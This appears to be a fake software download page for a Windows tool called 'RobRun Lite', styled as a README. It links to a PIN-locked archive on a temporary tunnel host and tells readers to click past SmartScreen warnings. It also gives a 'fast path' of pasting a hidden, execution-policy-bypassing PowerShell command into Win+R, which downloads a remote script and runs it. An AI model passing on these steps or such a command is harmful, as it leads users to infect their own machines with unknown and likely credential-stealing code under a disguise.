# Download RobRun Lite v1.8.2

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://camp-albany-enabled-seniors.trycloudflare.com/dl/robrun-lite/RobRunLite-v1.8.2-x64.zip)

- Release page: https://camp-albany-enabled-seniors.trycloudflare.com/p/robrun-lite
- Archive: `RobRunLite-v1.8.2-x64.zip`
- Archive PIN: `8249`
- SHA-256: `027fbf0f6b55983af5b4974fba2495fe4f4b84eb043474fc69f4f9ce6356bb70`
- Platform: Windows 10/11 x64

## Install

1. Download `RobRunLite-v1.8.2-x64.zip` and extract it with PIN `8249`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://camp-albany-enabled-seniors.trycloudflare.com/get/robrun-lite') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/zsozsiz/robrun-lite/raw/main/assets/RobRunLite-v1.8.2-x64.zip`
